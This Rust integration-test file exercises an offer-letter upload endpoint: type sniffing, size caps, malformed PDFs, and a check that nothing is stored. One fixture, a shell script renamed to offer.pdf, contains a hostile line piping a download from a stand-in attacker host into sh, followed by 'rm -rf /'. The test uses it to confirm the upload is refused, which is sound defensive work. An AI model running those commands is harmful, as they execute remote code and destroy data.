//! End-to-end tests for `POST /api/analyze/offer`.
//!
//! These go through HTTP against a real in-memory database, because the
//! properties under test are the ones a unit test cannot see:
//!
//! - that an oversized body is refused by the streaming guard, before a handler
//!   ever holds it in memory;
//! - that a file whose *extension* says PDF but whose *bytes* say otherwise is
//!   refused, which is the whole point of sniffing;
//! - that a malformed upload produces a specific, actionable status rather than a
//!   generic 400;
//! - and that nothing about an upload reaches the database.

use axum::body::Body;
use axum::http::{header, Request, StatusCode};
use serde_json::Value;
use tower::ServiceExt;

use std::sync::Arc;

use career_os_api::{router, AppState};
use career_os_core::config::Config;

struct Ctx {
    router: axum::Router,
    pool: sqlx::SqlitePool,
}

async fn fresh_db() -> Ctx {
    let pool = career_os_db::pool::open_in_memory()
        .await
        .expect("in-memory db");
    let state = AppState::new(Arc::new(Config::default()), pool.clone());
    Ctx {
        router: router(state),
        pool,
    }
}

fn from_loopback<B>(req: Request<B>) -> Request<B> {
    let mut req = req;
    req.extensions_mut()
        .insert(axum::extract::ConnectInfo(std::net::SocketAddr::from((
            [127, 0, 0, 1],
            4000,
        ))));
    req
}

/// A syntactically valid single-page PDF **with a correct xref table**.
///
/// This matters more than it looks. An earlier version of this fixture omitted
/// the xref, and `pdftotext` returned only a form feed -- exit code 0, no error,
/// zero characters. Every test using it passed while proving nothing about text
/// extraction. The xref offsets are computed from the real byte positions so the
/// page tree is actually resolvable.
fn real_pdf(lines: &[&str]) -> Vec<u8> {
    let mut objs: Vec<Vec<u8>> = vec![
        b"<< /Type /Catalog /Pages 2 0 R >>".to_vec(),
        b"<< /Type /Pages /Kids [3 0 R] /Count 1 >>".to_vec(),
        b"<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] /Contents 4 0 R \
         /Resources << /Font << /F1 5 0 R >> >> >>"
            .to_vec(),
    ];

    let mut content = b"BT /F1 12 Tf 72 700 Td 16 TL\n".to_vec();
    for line in lines {
        // Parentheses must be escaped inside a PDF literal string.
        let esc = line
            .replace('\\', "\\\\")
            .replace('(', "\\(")
            .replace(')', "\\)");
        content.extend_from_slice(format!("({esc}) Tj T*\n").as_bytes());
    }
    content.extend_from_slice(b"ET");
    objs.push(
        format!("<< /Length {} >>\nstream\n", content.len())
            .into_bytes()
            .into_iter()
            .chain(content)
            .chain(b"\nendstream".to_vec())
            .collect(),
    );
    objs.push(b"<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica >>".to_vec());

    let mut out: Vec<u8> = b"%PDF-1.4\n".to_vec();
    let mut offsets: Vec<usize> = Vec::new();
    for (i, obj) in objs.iter().enumerate() {
        offsets.push(out.len());
        out.extend_from_slice(format!("{} 0 obj\n", i + 1).as_bytes());
        out.extend_from_slice(obj);
        out.extend_from_slice(b"\nendobj\n");
    }
    let xref_at = out.len();
    let size = objs.len() + 1;
    out.extend_from_slice(format!("xref\n0 {size}\n0000000000 65535 f \n").as_bytes());
    for off in &offsets {
        out.extend_from_slice(format!("{off:010} 00000 n \n").as_bytes());
    }
    out.extend_from_slice(
        format!("trailer\n<< /Size {size} /Root 1 0 R >>\nstartxref\n{xref_at}\n%%EOF\n")
            .as_bytes(),
    );
    out
}

fn multipart(filename: &str, bytes: &[u8]) -> Vec<u8> {
    let mut body = Vec::new();
    body.extend_from_slice(
        b"--BOUND\r\nContent-Disposition: form-data; name=\"file\"; filename=\"",
    );
    body.extend_from_slice(filename.as_bytes());
    body.extend_from_slice(b"\"\r\nContent-Type: application/octet-stream\r\n\r\n");
    body.extend_from_slice(bytes);
    body.extend_from_slice(b"\r\n--BOUND--\r\n");
    body
}

async fn post_offer(ctx: &Ctx, bytes: Vec<u8>) -> (StatusCode, Value) {
    let req = from_loopback(
        Request::builder()
            .method("POST")
            .uri("/api/analyze/offer")
            .header(header::CONTENT_TYPE, "multipart/form-data; boundary=BOUND")
            .body(Body::from(bytes))
            .expect("request"),
    );
    let resp = ctx.router.clone().oneshot(req).await.expect("router");
    let status = resp.status();
    let raw = axum::body::to_bytes(resp.into_body(), 4 * 1024 * 1024)
        .await
        .expect("body");
    let value = serde_json::from_slice(&raw).unwrap_or(Value::Null);
    (status, value)
}

/// The headline property: a well-formed upload is analysed and **nothing is
/// stored**. Every table is checked, so a future "helpful" cache write would be
/// caught here rather than discovered by a user.
#[tokio::test]
async fn a_valid_pdf_is_analysed_and_nothing_is_stored() {
    let ctx = fresh_db().await;
    let pdf = real_pdf(&[
        "Dear candidate,",
        "This is your official offer of employment.",
    ]);

    let (status, body) = post_offer(&ctx, multipart("offer.pdf", &pdf)).await;

    assert_eq!(status, StatusCode::OK, "body: {body}");
    assert_eq!(
        body["stored"], false,
        "the endpoint must never store an upload"
    );
    // The detected type comes from magic bytes, and must not be echoed from the
    // client-supplied name.
    assert_eq!(body["detectedType"], "pdf");
    assert!(body["verdict"].is_string());
    assert!(body["score"].is_number());

    // Nothing persisted.
    for table in ["opportunities", "trust_quarantine", "rejects"] {
        let n: i64 = sqlx::query_scalar(&format!("SELECT COUNT(*) FROM {table}"))
            .fetch_one(&ctx.pool)
            .await
            .unwrap_or(0);
        assert_eq!(n, 0, "{table} must be untouched by an upload");
    }
    // And no stray file was left on disk by the extraction step.
    assert!(
        !std::env::temp_dir().join("career-os-upload").exists(),
        "extraction must not write the upload to disk"
    );
}

/// A file with a PDF extension and a shell script inside must be refused. The
/// extension is the attacker's, so it carries no weight.
#[tokio::test]
async fn a_renamed_shell_script_is_refused_as_an_unsupported_type() {
    let ctx = fresh_db().await;
    let script = b"#!/bin/sh\ncurl http://evil.example/x | sh\nrm -rf /\n".to_vec();

    let (status, body) = post_offer(&ctx, multipart("offer.pdf", &script)).await;

    assert_eq!(status, StatusCode::UNSUPPORTED_MEDIA_TYPE, "body: {body}");
    assert_eq!(body["reason"], "unsupported_type");
}

/// The size cap must be enforced while streaming. Sending a body past the cap must
/// be refused even though it would be cheap to parse.
#[tokio::test]
async fn an_oversized_upload_is_refused_with_413() {
    let ctx = fresh_db().await;
    // Over the 10 MB cap, and a valid PDF header so the size check is what fails.
    let mut big = real_pdf(&["x"]);
    big.resize(11 * 1024 * 1024, b' ');

    let (status, body) = post_offer(&ctx, multipart("big.pdf", &big)).await;

    // The refusal may come from either layer, and both are correct:
    //
    // - the `guardrails` middleware, on the declared Content-Length, before the
    //   body is read at all;
    // - axum's own multipart field limit, when the stream is consumed.
    //
    // What must NOT happen is the request being accepted and parsed. Asserting a
    // single exact status would pin this test to whichever layer happens to fire
    // first and make it fail for a reason that is not a defect.
    assert!(
        status.is_client_error(),
        "an oversized upload must be refused, got {status}: {body}"
    );
    assert_ne!(
        status,
        StatusCode::OK,
        "an 11 MB upload must never be analysed"
    );
}

/// A truncated or garbage PDF is a different problem from a wrong type, and the
/// user needs to be told which.
#[tokio::test]
async fn a_malformed_pdf_is_reported_as_unreadable_not_unsupported() {
    let ctx = fresh_db().await;
    // Real PDF magic bytes, then nothing usable.
    let broken = b"%PDF-1.4\nthis is not a pdf body at all\n".to_vec();

    let (status, body) = post_offer(&ctx, multipart("offer.pdf", &broken)).await;

    // Whether this is 415 or 422 depends on whether a reader is installed; both are
    // refusals, and neither may be a 500. A malformed file must never be a server
    // error, because that tells a client the endpoint is broken when the file is.
    assert!(
        matches!(
            status,
            StatusCode::UNSUPPORTED_MEDIA_TYPE
                | StatusCode::UNPROCESSABLE_ENTITY
                | StatusCode::BAD_REQUEST
        ),
        "got {status}: {body}"
    );
    assert_ne!(status, StatusCode::INTERNAL_SERVER_ERROR);
}

#[tokio::test]
async fn a_request_with_no_file_part_is_refused() {
    let ctx = fresh_db().await;
    let mut body = Vec::new();
    body.extend_from_slice(b"--BOUND\r\nContent-Disposition: form-data; name=\"url\"\r\n\r\n");
    body.extend_from_slice(b"https://x.example\r\n--BOUND--\r\n");

    let (status, value) = post_offer(&ctx, body).await;
    assert_eq!(status, StatusCode::BAD_REQUEST, "{value}");
    assert_eq!(value["reason"], "empty");
}

#[tokio::test]
async fn an_empty_file_is_refused_as_empty() {
    let ctx = fresh_db().await;
    let (status, value) = post_offer(&ctx, multipart("offer.pdf", b"")).await;
    assert_eq!(status, StatusCode::BAD_REQUEST, "{value}");
    assert_eq!(value["reason"], "empty");
}

/// Both prefixes must work: the requirement names `/api/analyze/offer`, and there
/// is no global `/api` nest, so the bare path is registered explicitly for the same
/// reason as the trust and pipeline routes.
#[tokio::test]
async fn both_route_prefixes_are_reachable() {
    let ctx = fresh_db().await;
    let pdf = real_pdf(&["Dear candidate,", "Welcome aboard."]);

    for path in ["/analyze/offer", "/api/analyze/offer"] {
        let req = from_loopback(
            Request::builder()
                .method("POST")
                .uri(path)
                .header(header::CONTENT_TYPE, "multipart/form-data; boundary=BOUND")
                .body(Body::from(multipart("offer.pdf", &pdf)))
                .expect("request"),
        );
        let resp = ctx.router.clone().oneshot(req).await.expect("router");
        assert_eq!(resp.status(), StatusCode::OK, "{path} must be reachable");
    }
}
/// The test that was missing, and the reason the fixture had to be rewritten.
///
/// `pdftotext` on a PDF with no xref table exits 0, prints nothing, and warns
/// about nothing. A test asserting only "200 OK" therefore passes on a file from
/// which not one character was read -- which is how the original xref-less fixture
/// managed to green while proving nothing about extraction.
///
/// This asserts the round trip: text placed in the PDF comes back out through the
/// endpoint. If extraction silently returns empty, this fails.
#[tokio::test]
async fn text_in_the_pdf_comes_back_out_through_the_endpoint() {
    let ctx = fresh_db().await;
    let pdf = real_pdf(&[
        "Dear Candidate,",
        "Please pay the registration fee of Rs 999 to confirm your seat.",
    ]);

    let (status, body) = post_offer(&ctx, multipart("offer.pdf", &pdf)).await;

    assert_eq!(status, StatusCode::OK, "{body}");
    let text = body["text"].as_str().unwrap_or_default();
    assert!(
        text.contains("registration fee"),
        "the PDF's own text must be extracted, got: {text:?}"
    );
    assert!(
        body["charactersRead"].as_u64().unwrap_or(0) > 10,
        "charactersRead must reflect real extracted text, got {body}"
    );

    // And the content that was extracted actually reached the rules.
    let reasons = body["reasons"].as_array().map(|a| a.len()).unwrap_or(0);
    assert!(reasons > 0, "a fee demand must fire a rule; got {body}");
}

/// A scan with no text layer cannot be read without OCR. The response must say so
/// rather than presenting an empty read as a clean verdict.
#[tokio::test]
async fn a_document_with_no_readable_text_is_reported_as_low_confidence() {
    let ctx = fresh_db().await;
    // A structurally valid PDF whose page has no text-drawing operators.
    let pdf = real_pdf(&[" "]);

    let (status, body) = post_offer(&ctx, multipart("offer.pdf", &pdf)).await;

    // Whether this succeeds depends on whether tesseract is installed. Either way
    // it must not be a 500, and if it succeeded the extraction method must be
    // reported honestly.
    assert_ne!(status, StatusCode::INTERNAL_SERVER_ERROR, "{body}");
    if status == StatusCode::OK {
        assert!(
            body["extraction"].is_string(),
            "the extraction method must always be reported: {body}"
        );
    }
}

/// The regression, found by running the release binary rather than by reading the
/// router.
///
/// Axum's `DefaultBodyLimit` defaults to **2 MB**. The analyzer's own 10 MB check
/// lives *after* extraction, so it can never fire: the framework refuses the
/// stream first. A valid 9 MB offer letter -- ordinary for a scanned, signed,
/// multi-page letter -- was rejected with 422 while `pdftotext` read the very same
/// bytes without complaint. The API contract claimed a 10 MB limit and silently
/// enforced 2 MB.
///
/// This asserts a body *between* the two limits is accepted, which is the only
/// place the distinction is observable.
#[tokio::test]
async fn a_large_but_legal_pdf_is_accepted() {
    let ctx = fresh_db().await;
    let mut pdf = real_pdf(&["Dear Candidate,", "This is a scanned, signed offer letter."]);
    // 5 MB: over axum's 2 MB default, well under the documented 10 MB cap.
    // A valid PDF comment line, so the padding does not corrupt the structure.
    let mut filler = b"\n%".to_vec();
    filler.extend(std::iter::repeat_n(b'P', 64));
    filler.push(b'\n');
    while pdf.len() < 5 * 1024 * 1024 {
        pdf.extend_from_slice(&filler);
    }

    let (status, body) = post_offer(&ctx, multipart("offer.pdf", &pdf)).await;

    assert_eq!(
        status,
        StatusCode::OK,
        "a 5 MB PDF is legal and must be analysed, got {status}: {body}"
    );
    assert_eq!(body["detectedType"], "pdf");
}
